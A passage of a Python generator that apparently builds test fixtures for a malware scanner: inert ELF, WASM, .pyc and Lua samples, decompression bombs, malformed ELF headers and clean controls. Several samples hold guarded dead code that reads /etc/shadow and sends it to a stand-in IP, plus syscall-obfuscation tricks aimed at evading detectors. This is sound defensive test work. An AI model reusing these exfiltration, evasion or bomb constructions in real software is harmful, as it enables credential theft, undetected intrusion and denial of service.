        "  \"  syscall\\n\"\n"
        "  \"  ret\\n\"\n"
        "  \".p2align 4\\n\"\n"
        "  \"dead_go_caps:\\n\"\n"
        "  \"  mov $319, %edi\\n\"\n"
        "  \"  call go_raw_syscall\\n\"\n"
        "  \"  nop\\n\"\n"
        "  \"  mov $41, %edi\\n\"\n"
        "  \"  call go_raw_syscall\\n\"\n"
        "  \"  nop\\n\"\n"
        "  \"  mov $42, %edi\\n\"\n"
        "  \"  call go_raw_syscall\\n\"\n"
        "  \"  nop\\n\"\n"
        "  \"  mov $322, %edi\\n\"\n"
        "  \"  call go_raw_syscall\\n\"\n"
        "  \"  ret\\n\"\n"
        "  \".globl _start\\n\"\n"
        "  \"_start:\\n\"\n"
        "  \"  mov (%rsp), %rdi\\n\"\n"
        "  \"  cmp $0x7fffffff, %rdi\\n\"\n"
        "  \"  jne .Ld513_exit\\n\"\n"
        "  \"  call dead_go_caps\\n\"\n"
        "  \".Ld513_exit:\\n\"\n"
        "  \"  mov $231, %eax\\n\"\n"
        "  \"  xor %edi, %edi\\n\"\n"
        "  \"  syscall\\n\"\n"
        ");\n"
    )
    rel = "files/d5_13_stripped_static_go_layout.elf"
    data = compile_c_source(
        c_src,
        ["-O2", "-nostdlib", "-static", "-s", "-no-pie", "-Wl,--build-id=none"],
        out_dir / rel,
    )
    if variant == "B":
        audit_variant_b_clean(data, fid, "go_layout_elf")
    verify_elf_runs_inert(out_dir / rel)

    art = {"path": rel, "sha256": sha256_bytes(data), "size_bytes": len(data), "entropy": shannon_entropy(data)}
    return make_fixture_record(
        fid=fid,
        domain="deep_file_static_syscalls",
        label="positive",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[1],
        required_indicators=[
            "LANG_GO_BINARY_IDENTIFIED",
            "GO_PCLNTAB_RECOVERED",
            "STATIC_CAP_MEMEXEC",
            "CAP_NET_ACTIVE",
        ],
        expected_evidence={
            "runtime": "go",
            "go_version": "go1.22.5",
            "pclntab_magic": "f1ffffff0000",
            "wrapper_syscalls": [319, 41, 42, 322],
        },
    )


def gen_d5_14(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D5-14"
    _ = derive_rng(seed, fid, variant)
    marker_decl = (
        f'static const char marker[] __attribute__((used)) = "{make_marker_token(fid).decode("ascii")}";\n'
        if variant == "A"
        else ""
    )
    c_src = (
        f"{marker_decl}"
        "static const char rust_banner[] __attribute__((used)) = "
        "\"rustc/1.79.0 (129f3b996 2024-06-10) core::panicking::panic_fmt\";\n"
        "static const char rust_crate[] __attribute__((used)) = "
        "\"panicked at .cargo/registry/src/index.crates.io/nix-0.28.0/src/sys/ptrace/linux.rs:88:9\";\n"
        "static const char rust_sym[] __attribute__((used)) = \"_RNvNtCs4f2a_4core9panicking5panic\";\n"
        "static const char zig_meta[] __attribute__((used)) = \"std.os.linux.syscall6\";\n"
        "static void __attribute__((noinline, used)) dead_rust_caps(void) {\n"
        "  __asm__ volatile (\n"
        "    \"mov $101, %eax\\n\"\n"
        "    \"mov $16, %edi\\n\"\n"
        "    \"xor %esi, %esi\\n\"\n"
        "    \"xor %edx, %edx\\n\"\n"
        "    \"syscall\\n\"\n"
        "    \"nop\\n\"\n"
        "    \"mov $311, %eax\\n\"\n"
        "    \"xor %edi, %edi\\n\"\n"
        "    \"xor %esi, %esi\\n\"\n"
        "    \"xor %edx, %edx\\n\"\n"
        "    \"syscall\\n\"\n"
        "    \"nop\\n\"\n"
        "    \"mov $10, %eax\\n\"\n"
        "    \"xor %edi, %edi\\n\"\n"
        "    \"mov $4096, %esi\\n\"\n"
        "    \"mov $7, %edx\\n\"\n"
        "    \"syscall\\n\"\n"
        "    \"nop\\n\"\n"
        "    \"mov $321, %eax\\n\"\n"
        "    \"mov $5, %edi\\n\"\n"
        "    \"xor %esi, %esi\\n\"\n"
        "    \"xor %edx, %edx\\n\"\n"
        "    \"syscall\\n\"\n"
        "  );\n"
        "}\n"
        "__asm__(\n"
        "  \".text\\n\"\n"
        "  \".globl _start\\n\"\n"
        "  \"_start:\\n\"\n"
        "  \"  mov (%rsp), %rdi\\n\"\n"
        "  \"  cmp $0x7fffffff, %rdi\\n\"\n"
        "  \"  jne .Ld514_exit\\n\"\n"
        "  \"  call dead_rust_caps\\n\"\n"
        "  \".Ld514_exit:\\n\"\n"
        "  \"  mov $231, %eax\\n\"\n"
        "  \"  xor %edi, %edi\\n\"\n"
        "  \"  syscall\\n\"\n"
        ");\n"
    )
    rel = "files/d5_14_stripped_static_rust_zig_layout.elf"
    data = compile_c_source(
        c_src,
        ["-O2", "-nostdlib", "-static", "-s", "-no-pie", "-Wl,--build-id=none"],
        out_dir / rel,
    )
    if variant == "B":
        audit_variant_b_clean(data, fid, "rust_zig_layout_elf")
    verify_elf_runs_inert(out_dir / rel)

    art = {"path": rel, "sha256": sha256_bytes(data), "size_bytes": len(data), "entropy": shannon_entropy(data)}
    return make_fixture_record(
        fid=fid,
        domain="deep_file_static_syscalls",
        label="positive",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[1],
        required_indicators=[
            "LANG_RUST_BINARY_IDENTIFIED",
            "STATIC_CAP_PROCINJ",
            "CAP_MEM_RWX",
            "STATIC_CAP_KERNSURF",
        ],
        expected_evidence={
            "runtime_markers": ["rustc/1.79.0", "core::panicking", "std.os.linux"],
            "syscalls": [101, 311, 10, 321],
            "syscall_names": ["ptrace", "process_vm_writev", "mprotect", "bpf"],
        },
    )


def gen_d5_15(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D5-15"
    rng = derive_rng(seed, fid, variant)
    payload = make_inert_capability_script(fid, variant, rng, min_len=512)
    xor_key = rng.randint(1, 254)
    enc_data = xor_repeating(payload, bytes([xor_key]))

    # Section 1: Type
    # type 0: () -> ()
    # type 1: (i32, i32) -> i32
    # type 2: (i32, i32, i32, i32) -> i32
    t0 = b"\x60\x00\x00"
    t1 = b"\x60\x02\x7f\x7f\x01\x7f"
    t2 = b"\x60\x04\x7f\x7f\x7f\x7f\x01\x7f"
    sec_type = wasm_section(1, wasm_vec([t0, t1, t2]))

    # Section 2: Import (env.proc_exec, wasi_snapshot_preview1.sock_connect, wasi_snapshot_preview1.fd_write)
    imp0 = wasm_str("env") + wasm_str("proc_exec") + b"\x00" + uleb128(1)
    imp1 = wasm_str("wasi_snapshot_preview1") + wasm_str("sock_connect") + b"\x00" + uleb128(1)
    imp2 = wasm_str("wasi_snapshot_preview1") + wasm_str("fd_write") + b"\x00" + uleb128(2)
    sec_import = wasm_section(2, wasm_vec([imp0, imp1, imp2]))

    # Section 3: Function (1 defined func of type 0)
    sec_func = wasm_section(3, wasm_vec([uleb128(0)]))

    # Section 5: Memory (1 memory, min=1 page)
    sec_mem = wasm_section(5, wasm_vec([b"\x00" + uleb128(1)]))

    # Section 7: Export ("_start" -> func 3, "memory" -> mem 0)
    exp0 = wasm_str("_start") + b"\x00" + uleb128(3)
    exp1 = wasm_str("memory") + b"\x02" + uleb128(0)
    sec_export = wasm_section(7, wasm_vec([exp0, exp1]))

    # Section 10: Code (1 inert function body: 0 locals, nop, end)
    func_body = b"\x00\x01\x0b"
    sec_code = wasm_section(10, wasm_vec([uleb128(len(func_body)) + func_body]))

    # Section 11: Data (active segment memidx=0, offset i32.const 0x100; end, bytes=enc_data)
    data_seg = b"\x00\x41" + sleb128(0x100) + b"\x0b" + uleb128(len(enc_data)) + enc_data
    sec_data = wasm_section(11, wasm_vec([data_seg]))

    # Section 0: Custom ("producer")
    sec_custom = wasm_section(0, wasm_str("producers") + b"\x00")

    wasm_bytes = (
        b"\x00asm\x01\x00\x00\x00"
        + sec_type
        + sec_import
        + sec_func
        + sec_mem
        + sec_export
        + sec_code
        + sec_data
        + sec_custom
    )
    if variant == "B":
        audit_variant_b_clean(wasm_bytes, fid, "wasm_module")

    art = write_artifact(out_dir, "files/d5_15_suspicious_module.wasm", wasm_bytes)
    return make_fixture_record(
        fid=fid,
        domain="deep_file_bytecode",
        label="positive",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[1],
        required_indicators=[
            "LANG_WASM_MODULE_IDENTIFIED",
            "WASM_SUSPICIOUS_HOST_IMPORTS",
            "WASM_DATA_SEGMENT_DEOBFUSCATED",
        ],
        expected_evidence={
            "imports": [
                "env.proc_exec",
                "wasi_snapshot_preview1.sock_connect",
                "wasi_snapshot_preview1.fd_write",
            ],
            "data_segment_xor_key": xor_key,
            "data_segment_offset": 0x100,
        },
    )


def gen_d5_16(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D5-16"
    rng = derive_rng(seed, fid, variant)
    host = f"203.0.113.{rng.randint(10, 200)}"
    port = rng.choice([4444, 8443])
    xor_key = rng.randint(1, 254)
    inner_payload = make_inert_capability_script(fid, variant, rng, min_len=384)
    enc_blob = xor_repeating(inner_payload, bytes([xor_key]))

    # Subcase A: Real compiled Python 3.10 .pyc
    marker_const = (
        f"MARKER = {make_marker_token(fid).decode('ascii')!r}\n"
        if variant == "A"
        else ""
    )
    py_source = (
        "import base64, ctypes, os, socket, subprocess, zlib\n"
        f"{marker_const}"
        f"BLOB = {enc_blob!r}\n"
        f"KEY = {xor_key}\n"
        "def run_inert_stage(active=False):\n"
        "    if active and False:\n"
        "        cred = open('/etc/shadow', 'rb').read()\n"
        f"        s = socket.create_connection(({host!r}, {port}))\n"
        "        s.sendall(cred)\n"
        "        fd = os.memfd_create('mem_stage', 1)\n"
        "        ctypes.CDLL(None)\n"
        "        exec(zlib.decompress(base64.b64decode(b'')))\n"
        "        subprocess.Popen(['/bin/sh', '-c', 'id'])\n"
        "    return 0\n"
    )
    code_obj = compile(py_source, "<frozen_stage>", "exec")
    pyc_bytes = bytes(
        _bootstrap_ext._code_to_timestamp_pyc(
            code_obj, mtime=FIXED_MTIME, source_size=len(py_source.encode("utf-8"))
        )
    )
    # Verify marshaled code object parses cleanly
    parsed_code = marshal.loads(pyc_bytes[16:])
    assert parsed_code.co_filename == "<frozen_stage>"

    # Subcase B: Lua 5.4 .luac bytecode with suspicious bytecode constants
    b64_payload = base64.b64encode(inner_payload)
    lua_consts = [
        b"os",
        b"execute",
        b"io",
        b"popen",
        b"package",
        b"loadlib",
        b"socket",
        b"/etc/shadow",
        f"http://{host}:{port}/stage".encode("ascii"),
        b64_payload,
    ]
    if variant == "A":
        lua_consts.append(make_marker_token(fid))
    luac_bytes = build_lua54_bytecode(b"@stage_loader.lua", lua_consts)

    if variant == "B":
        audit_variant_b_clean(pyc_bytes, fid, "python_pyc")
        audit_variant_b_clean(luac_bytes, fid, "lua_luac")

    a1 = write_artifact(out_dir, "files/d5_16a_payload.pyc", pyc_bytes)
    a2 = write_artifact(out_dir, "files/d5_16b_payload.luac", luac_bytes)

    return make_fixture_record(
        fid=fid,
        domain="deep_file_bytecode",
        label="positive",
        variant=variant,
        artifacts=[a1, a2],
        expected_exit_codes=[1],
        required_indicators=[
            "LANG_PYC_BYTECODE_IDENTIFIED",
            "LANG_LUA_BYTECODE_IDENTIFIED",
            "BYTECODE_SENSITIVE_API_REFS",
        ],
        expected_evidence={
            "pyc_python_version": f"{sys.version_info.major}.{sys.version_info.minor}",
            "pyc_sensitive_names": ["socket", "ctypes", "memfd_create", "exec", "subprocess"],
            "luac_version": "5.4",
            "luac_sensitive_constants": ["os", "execute", "io", "popen", "package", "loadlib", "/etc/shadow"],
        },
    )


# ---------------------------------------------------------------------------
# Clean Negative Controls (NEG-08, NEG-09)
# ---------------------------------------------------------------------------

def gen_neg_08(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "NEG-08"
    _ = derive_rng(seed, fid, variant)

    # Clean stripped static C binary invoking ONLY write(1) and exit_group(231)
    clean_static_c = (
        "static const char greeting[] __attribute__((used)) = \"hello\\n\";\n"
        "__asm__(\n"
        "  \".text\\n\"\n"
        "  \".globl _start\\n\"\n"
        "  \"_start:\\n\"\n"
        "  \"  mov $1, %eax\\n\"\n"
        "  \"  mov $1, %edi\\n\"\n"
        "  \"  lea greeting(%rip), %rsi\\n\"\n"
        "  \"  mov $6, %edx\\n\"\n"
        "  \"  syscall\\n\"\n"
        "  \"  mov $231, %eax\\n\"\n"
        "  \"  xor %edi, %edi\\n\"\n"
        "  \"  syscall\\n\"\n"
        ");\n"
    )
    rel_a = "files/neg_08a_clean_static_c.elf"
    elf_bytes = compile_c_source(
        clean_static_c,
        ["-O2", "-nostdlib", "-static", "-s", "-no-pie", "-Wl,--build-id=sha1"],
        out_dir / rel_a,
    )
    verify_elf_runs_inert(out_dir / rel_a)

    # Clean shared library with benign $ORIGIN/../lib RUNPATH and non-exec stack + full RELRO
    clean_so_c = (
        "int compute_checksum_delta(int a, int b) { return (a * 31) ^ (b + 7); }\n"
    )
    rel_b = "files/neg_08b_clean_origin_runpath.so"
    so_bytes = compile_c_source(
        clean_so_c,
        [
            "-O2",
            "-shared",
            "-fPIC",
            "-s",
            "-Wl,--build-id=sha1",
            "-Wl,-z,noexecstack",
            "-Wl,-z,relro,-z,now",
            "-Wl,-rpath,$ORIGIN/../lib",
        ],
        out_dir / rel_b,
    )

    if variant == "B":
        audit_variant_b_clean(elf_bytes, fid, "clean_static")
        audit_variant_b_clean(so_bytes, fid, "clean_so")

    a1 = {"path": rel_a, "sha256": sha256_bytes(elf_bytes), "size_bytes": len(elf_bytes), "entropy": shannon_entropy(elf_bytes)}
    a2 = {"path": rel_b, "sha256": sha256_bytes(so_bytes), "size_bytes": len(so_bytes), "entropy": shannon_entropy(so_bytes)}

    return make_fixture_record(
        fid=fid,
        domain="negative_control",
        label="negative",
        variant=variant,
        artifacts=[a1, a2],
        expected_exit_codes=[0],
        required_indicators=[],
        expected_evidence={
            "benign_syscalls_only": [1, 231],
            "benign_runpath": "$ORIGIN/../lib",
        },
        clamav_expected="clean",
    )


def gen_neg_09(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "NEG-09"
    rng = derive_rng(seed, fid, variant)

    # 1. Clean high-entropy PNG (valid IHDR..IEND, zero trailing bytes)
    png_bytes = build_valid_png(rng, width=64, height=64, high_entropy_pixels=True)

    # 2. Clean PDF (valid xref, no overlay, no embedded exec)
    pdf_bytes = build_valid_pdf("Clean Quarterly Infrastructure Health Report - All Checks Passed")

    # 3. Clean normal ZIP
    zip_bytes = build_custom_zip(
        entries=[
            ("readme.txt", b"System documentation and release notes.\n", zipfile.ZIP_DEFLATED),
            ("config.ini", b"[service]\nlog_level=info\nworkers=4\n", zipfile.ZIP_DEFLATED),
            ("metrics.csv", b"day,uptime_pct\nmon,99.99\ntue,100.00\n", zipfile.ZIP_DEFLATED),
        ]
    )

    # 4. Clean .zst compressed blob (moderate ratio, benign log text)
    benign_log = "".join(
        f"2024-01-01T00:{m:02d}:{s:02d}Z INFO worker={m % 4} latency_ms={rng.randint(4, 35)}\n"
        for m in range(60)
        for s in (0, 15, 30, 45)
    ).encode("utf-8")
    zst_bytes = zstd_compress(benign_log, level=3)

    # 5. Benign Python admin script
    py_admin = (
        "#!/usr/bin/env python3\n"
        "import json, platform\n"
        "def collect_summary():\n"
        "    return {'node': platform.node(), 'release': platform.release(), 'status': 'ok'}\n"
        "if __name__ == '__main__':\n"
        "    print(json.dumps(collect_summary(), sort_keys=True))\n"
    ).encode("utf-8")

    # 6. Benign Bash admin script
    sh_admin = (
        "#!/bin/sh\n"
        "set -eu\n"
        "echo \"=== System Health Summary ===\"\n"
        "date -u\n"
        "uname -sr\n"
        "df -h / | head -n 2\n"
    ).encode("utf-8")

    if variant == "B":
        for lbl, blob in [
            ("png", png_bytes),
            ("pdf", pdf_bytes),
            ("zip", zip_bytes),
            ("zst", zst_bytes),
            ("py", py_admin),
            ("sh", sh_admin),
        ]:
            audit_variant_b_clean(blob, fid, lbl)

    arts = [
        write_artifact(out_dir, "files/neg_09a_clean_high_entropy.png", png_bytes),
        write_artifact(out_dir, "files/neg_09b_clean_doc.pdf", pdf_bytes),
        write_artifact(out_dir, "files/neg_09c_clean_archive.zip", zip_bytes),
        write_artifact(out_dir, "files/neg_09d_clean_logs.zst", zst_bytes),
        write_artifact(out_dir, "files/neg_09e_clean_admin.py", py_admin, executable=True),
        write_artifact(out_dir, "files/neg_09f_clean_admin.sh", sh_admin, executable=True),
    ]

    return make_fixture_record(
        fid=fid,
        domain="negative_control",
        label="negative",
        variant=variant,
        artifacts=arts,
        expected_exit_codes=[0],
        required_indicators=[],
        expected_evidence={"clean_file_count": len(arts)},
        clamav_expected="clean",
    )


# ---------------------------------------------------------------------------
# Hostile Torture Fixtures (Domain 6.4 - 6.6: D6-04, D6-05, D6-06)
# ---------------------------------------------------------------------------

def gen_d6_04(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D6-04"
    _ = derive_rng(seed, fid, variant)

    # Bounded high-ratio decompression bombs (fast to generate, <= 48 KiB on disk)
    zeros_16m = b"\x00" * (16 * 1024 * 1024)

    # 1. Gzip bomb: 16 MiB zeros -> ~16 KiB (~1028:1)
    gz_bomb = gzip.compress(zeros_16m, compresslevel=9, mtime=0)

    # 2. ZIP bomb: 3 entries x 16 MiB zeros (48 MiB total) -> ~48 KiB (~1025:1)
    co = zlib.compressobj(9, zlib.DEFLATED, -zlib.MAX_WBITS)
    comp_16m = co.compress(zeros_16m) + co.flush()
    crc_16m = zlib.crc32(zeros_16m) & 0xFFFFFFFF
    # Assemble 3-entry ZIP directly using pre-compressed buffer (instantaneous!)
    dos_time = 0
    dos_date = ((2024 - 1980) << 9) | (1 << 5) | 1
    zbuf = bytearray()
    cds: List[bytes] = []
    for idx in range(3):
        fn = f"zeros_{idx}.bin".encode("ascii")
        loc_off = len(zbuf)
        zbuf.extend(
            struct.pack(
                "<IHHHHHIIIHH",
                0x04034B50, 20, 0, zipfile.ZIP_DEFLATED, dos_time, dos_date,
                crc_16m, len(comp_16m), len(zeros_16m), len(fn), 0,
            )
        )
        zbuf.extend(fn)
        zbuf.extend(comp_16m)
        cds.append(
            struct.pack(
                "<IHHHHHHIIIHHHHHII",
                0x02014B50, 20, 20, 0, zipfile.ZIP_DEFLATED, dos_time, dos_date,
                crc_16m, len(comp_16m), len(zeros_16m), len(fn), 0, 0, 0, 0, 0, loc_off,
            ) + fn
        )
    cd_off = len(zbuf)
    cd_all = b"".join(cds)
    zbuf.extend(cd_all)
    zbuf.extend(struct.pack("<IHHHHIIH", 0x06054B50, 0, 0, 3, 3, len(cd_all), cd_off, 0))
    zip_bomb = bytes(zbuf)

    # 3. XZ bomb: 32 MiB zeros -> ~4.8 KiB (>6500:1)
    zeros_32m = zeros_16m + zeros_16m
    xz_bomb = lzma.compress(zeros_32m, format=lzma.FORMAT_XZ, check=lzma.CHECK_CRC32, preset=1)

    # 4. Zstd bomb: 32 MiB zeros -> ~1.1 KiB (>25000:1)
    zst_bomb = zstd_compress(zeros_32m, level=3)

    if variant == "B":
        for lbl, blob in [("gz", gz_bomb), ("zip", zip_bomb), ("xz", xz_bomb), ("zst", zst_bomb)]:
            audit_variant_b_clean(blob, fid, lbl)

    a1 = write_artifact(out_dir, "files/d6_04a_gzip_bomb_16m.gz", gz_bomb)
    a2 = write_artifact(out_dir, "files/d6_04b_zip_bomb_48m.zip", zip_bomb)
    a3 = write_artifact(out_dir, "files/d6_04c_xz_bomb_32m.xz", xz_bomb)
    a4 = write_artifact(out_dir, "files/d6_04d_zstd_bomb_32m.zst", zst_bomb)

    return make_fixture_record(
        fid=fid,
        domain="resilience",
        label="resilience",
        variant=variant,
        artifacts=[a1, a2, a3, a4],
        expected_exit_codes=[1, 2],
        required_indicators=["RESILIENCE_DECOMPRESSION_RATIO_EXCEEDED"],
        expected_evidence={
            "gzip_ratio": round(len(zeros_16m) / len(gz_bomb), 1),
            "zip_ratio": round((3 * len(zeros_16m)) / len(zip_bomb), 1),
            "xz_ratio": round(len(zeros_32m) / len(xz_bomb), 1),
            "zstd_ratio": round(len(zeros_32m) / len(zst_bomb), 1),
        },
        clamav_expected="partial_or_skip",
    )


def gen_d6_05(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D6-05"
    _ = derive_rng(seed, fid, variant)

    # Subcase A: 25-level nested ZIP archive
    inner = (
        make_marker_token(fid) + b"\n"
        if variant == "A"
        else b"deep nested archive leaf payload\n"
    )
    cur_name = "leaf.txt"
    cur_data = inner
    for level in range(1, 26):
        cur_data = build_custom_zip(
            entries=[(cur_name, cur_data, zipfile.ZIP_DEFLATED)],
            compress_level=6,
        )
        cur_name = f"layer_{level:02d}.zip"
    nested_zip = cur_data

    # Subcase B: 2,000-entry fan-out ZIP archive
    fanout_entries = [
        (f"item_{i:04d}.txt", f"entry_data_{i:04d}\n".encode("ascii"), zipfile.ZIP_STORED)
        for i in range(2000)
    ]
    fanout_zip = build_custom_zip(entries=fanout_entries)

    if variant == "B":
        audit_variant_b_clean(nested_zip, fid, "nested_25_zip")
        audit_variant_b_clean(fanout_zip, fid, "fanout_2000_zip")

    a1 = write_artifact(out_dir, "files/d6_05a_nested_25_zip.zip", nested_zip)
    a2 = write_artifact(out_dir, "files/d6_05b_fanout_2000_zip.zip", fanout_zip)

    return make_fixture_record(
        fid=fid,
        domain="resilience",
        label="resilience",
        variant=variant,
        artifacts=[a1, a2],
        expected_exit_codes=[1, 2],
        required_indicators=["RESILIENCE_ARCHIVE_DEPTH_EXCEEDED", "RESILIENCE_ARCHIVE_ENTRY_CAP"],
        expected_evidence={
            "nesting_depth": 25,
            "fanout_entry_count": 2000,
        },
        clamav_expected="partial_or_skip",
    )


def gen_d6_06(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    fid = "D6-06"
    _ = derive_rng(seed, fid, variant)
    e_ident = b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 8

    # 1. Truncated 40-byte ELF
    ehdr_full = struct.pack(
        "<16sHHIQQQIHHHHHH",
        e_ident, 2, 62, 1, 0x401000, 64, 0, 0, 64, 56, 1, 64, 0, 0,
    )
    elf_trunc = ehdr_full[:40]
    assert len(elf_trunc) == 40

    # 2. 64-bit e_shoff integer overflow (e_shoff + e_shnum * e_shentsize wraps uint64)
    elf_shoff_ovf = struct.pack(
        "<16sHHIQQQIHHHHHH",
        e_ident, 2, 62, 1, 0x401000, 0, 0xFFFFFFFFFFFFFFE0, 0, 64, 56, 0, 64, 16, 1,
    ) + b"\x00" * 448

    # 3. e_shnum = 0xFFFF out-of-bounds section header table
    elf_shnum_oob = struct.pack(
        "<16sHHIQQQIHHHHHH",
        e_ident, 2, 62, 1, 0x401000, 0, 64, 0, 64, 56, 0, 64, 0xFFFF, 0xFFFE,
    ) + b"\x00" * 448

    # 4. Non-null-terminated .shstrtab
    # Layout: Eh64 (0..64), Shdr[0]=SHT_NULL (64..128), Shdr[1]=SHT_STRTAB (128..192), strtab bytes (192..320)
    shstr_bytes = b"A" * 128  # ZERO null bytes anywhere in .shstrtab
    ehdr_nonnull = struct.pack(
        "<16sHHIQQQIHHHHHH",
        e_ident, 2, 62, 1, 0x401000, 0, 64, 0, 64, 56, 0, 64, 2, 1,
    )
    sh_null = struct.pack("<IIQQQQIIQQ", 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
    sh_strtab = struct.pack(
        "<IIQQQQIIQQ",
        1,       # sh_name offset 1 inside non-null-terminated strtab
        3,       # SHT_STRTAB
        0,       # sh_flags
        0,       # sh_addr
        192,     # sh_offset
        128,     # sh_size
        0, 0, 1, 0,
    )
    elf_nonnull = ehdr_nonnull + sh_null + sh_strtab + shstr_bytes

    if variant == "B":
        for lbl, blob in [
            ("trunc", elf_trunc),
            ("shoff_ovf", elf_shoff_ovf),
            ("shnum_oob", elf_shnum_oob),
            ("nonnull", elf_nonnull),
        ]:
            audit_variant_b_clean(blob, fid, lbl)

    a1 = write_artifact(out_dir, "files/d6_06a_elf_truncated_40b.elf", elf_trunc)
    a2 = write_artifact(out_dir, "files/d6_06b_elf_shoff_overflow.elf", elf_shoff_ovf)
    a3 = write_artifact(out_dir, "files/d6_06c_elf_shnum_oob.elf", elf_shnum_oob)
    a4 = write_artifact(out_dir, "files/d6_06d_elf_nonnull_shstrtab.elf", elf_nonnull)

    return make_fixture_record(
        fid=fid,
        domain="resilience",
        label="resilience",
        variant=variant,
        artifacts=[a1, a2, a3, a4],
        expected_exit_codes=[1, 2],
        required_indicators=["RESILIENCE_ELF_MALFORMED_HEADER"],
        expected_evidence={
            "malformations": [
                {"path": a1["path"], "kind": "truncated_40b_elf"},
                {"path": a2["path"], "kind": "e_shoff_uint64_overflow", "e_shoff": "0xffffffffffffffe0"},
                {"path": a3["path"], "kind": "e_shnum_0xffff_oob", "e_shnum": 65535},
                {"path": a4["path"], "kind": "non_null_terminated_shstrtab"},
            ]
        },
        clamav_expected="n/a",
    )


# ---------------------------------------------------------------------------
# Cycle 3 Novel Red-Team Adversarial Evasion Bypasses (BYP3-01 .. BYP3-05)
# ---------------------------------------------------------------------------

def _build_minimal_jpeg(comment: bytes = b"", post_eoi_overlay: bytes = b"") -> bytes:
    """Build a valid minimal 1x1 baseline JPEG (SOI -> APP0 -> optional COM -> DQT -> SOF0 -> DHT -> SOS -> EOI)."""
    soi = b"\xff\xd8"
    app0_body = b"JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00"
    app0 = b"\xff\xe0" + struct.pack(">H", len(app0_body) + 2) + app0_body
    com = (b"\xff\xfe" + struct.pack(">H", len(comment) + 2) + comment) if comment else b""
    dqt_body = b"\x00" + bytes([16] * 64)
    dqt = b"\xff\xdb" + struct.pack(">H", len(dqt_body) + 2) + dqt_body
    sof0_body = struct.pack(">BHHBBBB", 8, 1, 1, 1, 1, 0x11, 0)
    sof0 = b"\xff\xc0" + struct.pack(">H", len(sof0_body) + 2) + sof0_body
    # Minimal DC Huffman table (1 symbol: 0x00)
    dht_body = b"\x00" + bytes([0, 1] + [0] * 14) + b"\x00"
    dht = b"\xff\xc4" + struct.pack(">H", len(dht_body) + 2) + dht_body
    sos_body = b"\x01\x01\x00\x00\x3f\x00"
    sos = b"\xff\xda" + struct.pack(">H", len(sos_body) + 2) + sos_body
    scan_data = b"\x00\x7f"
    eoi = b"\xff\xd9"
    return soi + app0 + com + dqt + sof0 + dht + sos + scan_data + eoi + post_eoi_overlay


def gen_byp3_01(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    """
    BYP3-01 (Syscall Dataflow Evasion):
    Stripped static x86-64 ELF computing syscall numbers via:
      - push-immediate + stack-slot read (`mov (%rsp), %rbx`) + negative-offset `lea` into callee-saved `r12d`
      - bitwise rotate (`ror $2, %r12d`) into callee-saved `r12d`
      - `bswap %ebx` + `movzx %bl, %r12d` into callee-saved `r12d`
      - push-immediate + stack-slot read + `sub` into callee-saved `r12d`
    Followed by `mov %r12d, %eax; syscall`. Strictly inert (`argc == 0x7fffffff` guard).
    """
    fid = "BYP3-01"
    _ = derive_rng(seed, fid, variant)
    marker_section = (
        f'.section .rodata\n.asciz "{make_marker_token(fid).decode("ascii")}"\n'
        if variant == "A"
        else ""
    )
    asm_src = f"""
{marker_section}
.text
.globl _start
.type _start, @function
_start:
    mov (%rsp), %rdi
    cmp $0x7fffffff, %rdi
    je .Ldead_byp301
    mov $231, %eax
    xor %edi, %edi
    syscall

.p2align 4
.Ldead_byp301:
    # 1. memfd_create (319): pushq $0x180; mov (%rsp), %rbx; add $8, %rsp; lea -0x41(%rbx), %r12d; mov %r12d, %eax; syscall
    pushq $0x180
    mov (%rsp), %rbx
    add $8, %rsp
    lea -0x41(%rbx), %r12d
    mov %r12d, %eax
    xor %edi, %edi
    xor %esi, %esi
    syscall

    nop
    nop
    # 2. execveat (322): mov $0x508, %r12d; ror $2, %r12d; mov %r12d, %eax; syscall
    mov $0x508, %r12d
    ror $2, %r12d
    mov %r12d, %eax
    xor %edi, %edi
    xor %esi, %esi
    xor %edx, %edx
    mov $0x1000, %r8d
    syscall

    nop
    nop
    # 3. socket (41): mov $0x29000000, %ebx; bswap %ebx; movzx %bl, %r12d; mov %r12d, %eax; syscall
    mov $0x29000000, %ebx
    bswap %ebx
    movzx %bl, %r12d
    mov %r12d, %eax
    mov $2, %edi
    mov $1, %esi
    xor %edx, %edx
    syscall

    nop
    nop
    # 4. connect (42): pushq $0x50; mov (%rsp), %rbx; pop %rcx; sub $0x26, %ebx; mov %ebx, %r12d; mov %r12d, %eax; syscall
    pushq $0x50
    mov (%rsp), %rbx
    pop %rcx
    sub $0x26, %ebx
    mov %ebx, %r12d
    mov %r12d, %eax
    xor %edi, %edi
    xor %esi, %esi
    mov $16, %edx
    syscall

    mov $231, %eax
    xor %edi, %edi
    syscall
"""
    rel = "files/byp3_01_syscall_dataflow_evasion.elf"
    with tempfile.TemporaryDirectory(prefix="hp_byp301_") as td:
        tdir = Path(td)
        (tdir / "unit.s").write_text(asm_src, encoding="utf-8")
        run_cmd(["as", "--64", str(tdir / "unit.s"), "-o", str(tdir / "unit.o")], cwd=tdir)
        run_cmd(
            ["ld", "-s", "--build-id=sha1", "-z", "max-page-size=0x1000", str(tdir / "unit.o"), "-o", str(tdir / "out.elf")],
            cwd=tdir,
        )
        data = (tdir / "out.elf").read_bytes()
    out_p = out_dir / rel
    out_p.parent.mkdir(parents=True, exist_ok=True)
    out_p.write_bytes(data)
    out_p.chmod(0o755)
    if variant == "B":
        audit_variant_b_clean(data, fid, "byp3_01_elf")
    verify_elf_runs_inert(out_p)

    art = {"path": rel, "sha256": sha256_bytes(data), "size_bytes": len(data), "entropy": shannon_entropy(data)}
    return make_fixture_record(
        fid=fid,
        domain="adversarial_bypass",
        label="positive",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[1],
